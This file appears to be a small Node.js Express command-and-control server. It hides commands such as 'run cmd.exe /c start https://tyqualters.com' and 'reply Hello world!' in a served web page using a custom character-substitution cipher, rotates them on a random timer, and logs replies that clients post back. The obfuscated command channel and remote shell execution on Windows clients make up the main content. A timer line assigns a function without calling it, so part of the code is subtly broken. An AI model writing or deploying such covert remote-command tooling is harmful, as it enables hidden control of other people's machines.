const express = require("express");
const fs = require("fs");
const path = require("path");

const app = express();
const PORT = 3000;

app.use(express.text())

const commands = {
  'run': 'AA',
  'reply': 'BB'
};

const pairs = [];

// Begin auto generated
pairs.push({ '"^': ' ' });
pairs.push({ '|W': '!' });
pairs.push({ 'Vd': '"' });
pairs.push({ 'Q7': '#' });
pairs.push({ 'XX': '$' });
pairs.push({ '1N': '%' });
pairs.push({ '08': '&' });
pairs.push({ '.B': '\'' });
pairs.push({ 'h,': '(' });
pairs.push({ ';}': ')' });
pairs.push({ '1-': '*' });
pairs.push({ 'AL': '+' });
pairs.push({ 'qr': ',' });
pairs.push({ '}@': '-' });
pairs.push({ ';A': '.' });
pairs.push({ '[7': '/' });
pairs.push({ 'd{': '0' });
pairs.push({ 'XS': '1' });
pairs.push({ ']r': '2' });
pairs.push({ '9s': '3' });
pairs.push({ '~0': '4' });
pairs.push({ 'CG': '5' });
pairs.push({ '|p': '6' });
pairs.push({ 'M+': '7' });
pairs.push({ 'v(': '8' });
pairs.push({ '})': '9' });
pairs.push({ 'f)': ':' });
pairs.push({ 'zH': ';' });
pairs.push({ '7g': '<' });
pairs.push({ 'z5': '=' });
pairs.push({ '0i': '>' });
pairs.push({ '"k': '?' });
pairs.push({ 'B8': '@' });
pairs.push({ 'd}': 'A' });
pairs.push({ '\'"': 'B' });
pairs.push({ '.\'': 'C' });
pairs.push({ '&\\': 'D' });
pairs.push({ '/J': 'E' });
pairs.push({ 'kU': 'F' });
pairs.push({ '7#': 'G' });
pairs.push({ '%Y': 'H' });
pairs.push({ 'fC': 'I' });
pairs.push({ 'y)': 'J' });
pairs.push({ 'Fy': 'K' });
pairs.push({ 'QA': 'L' });
pairs.push({ 'YA': 'M' });
pairs.push({ 'V+': 'N' });
pairs.push({ 'At': 'O' });
pairs.push({ 'L$': 'P' });
pairs.push({ '@ ': 'Q' });
pairs.push({ '~l': 'R' });
pairs.push({ 'V]': 'S' });
pairs.push({ 'dp': 'T' });
pairs.push({ '{G': 'U' });
pairs.push({ '{"': 'V' });
pairs.push({ 'B+': 'W' });
pairs.push({ '$W': 'X' });
pairs.push({ '0q': 'Y' });
pairs.push({ 'p2': 'Z' });
pairs.push({ 'LD': '[' });
pairs.push({ '@]': '\\' });
pairs.push({ '4B': ']' });
pairs.push({ 'F-': '^' });
pairs.push({ 'wK': '_' });
pairs.push({ '[@': '`' });
pairs.push({ 'EW': 'a' });
pairs.push({ '6w': 'b' });
pairs.push({ '8Y': 'c' });
pairs.push({ '5v': 'd' });
pairs.push({ '8i': 'e' });
pairs.push({ 'LF': 'f' });
pairs.push({ '-w': 'g' });
pairs.push({ 'c]': 'h' });
pairs.push({ 'CJ': 'i' });
pairs.push({ 'Zv': 'j' });
pairs.push({ '{z': 'k' });
pairs.push({ 'n:': 'l' });
pairs.push({ 'C8': 'm' });
pairs.push({ '\'r': 'n' });
pairs.push({ '7X': 'o' });
pairs.push({ 'gT': 'p' });
pairs.push({ 'd4': 'q' });
pairs.push({ 'R>': 'r' });
pairs.push({ '5s': 's' });
pairs.push({ 'NU': 't' });
pairs.push({ '<K': 'u' });
pairs.push({ 'u?': 'v' });
pairs.push({ 'co': 'w' });
pairs.push({ '3U': 'x' });
pairs.push({ '8N': 'y' });
pairs.push({ 'en': 'z' });
pairs.push({ '^K': '{' });
pairs.push({ '2?': '|' });
pairs.push({ 'tN': '}' });
pairs.push({ 'Oh': '~' });

// End auto generated

pairs.push({ '..': '\0'})

function MakeCommand(str) {
  let finalString = "";
  let _ = str.split(' ');

  let command = _[0];
  if(commands[String(command)] !== undefined) {
    finalString += commands[String(command)];
  }

  else return `${finalString}..`;

  let args = str.substring(command.length + 1);
  for(let i = 0; i < args.length; i++) {
    for(pair of pairs) {
      let key = Object.keys(pair)[0]
      if(pair[key] == args[i]) finalString += key
    }
  }

  return `${finalString}..`;
}

const replacementString = `${MakeCommand('reply Hello world!')}${MakeCommand('run cmd.exe /c start https://tyqualters.com')}`

// Generate random number between 15 and 120
function randomNum() {
  return Math.floor(Math.random() * (120 - 15 + 1)) + 15
}

let updateTime = randomNum()
let oldDate = new Date()

app.post("/", (req, res) => {
  console.log(`Received reply: ${req.body}`)
  res.end();
});

app.get("/", (req, res) => {
  const filePath = path.join(__dirname, "index.html");

  fs.readFile(filePath, "utf8", (err, data) => {
    if (err) {
      res.status(500).send("Error reading index.html");
      return;
    }

    // Replace the first two % in order
    let replaced = data;
    if(Math.floor((new Date().getTime() - oldDate.getTime()) / 1000) >= updateTime) {
      oldDate = new Date()
      updateTime = randomNum
      // here you would update the code for the next command
      // setting a UID at the beginning of the message would help prevent repeating commands
    }

    replaced = replaced.replace("%", updateTime - Math.floor((new Date().getTime() - oldDate.getTime()) / 1000));
    replaced = replaced.replace("%", replacementString);

    res.send(replaced);
  });
});

app.listen(PORT, () => {
  console.log(`Server running at http://localhost:${PORT}`);
});
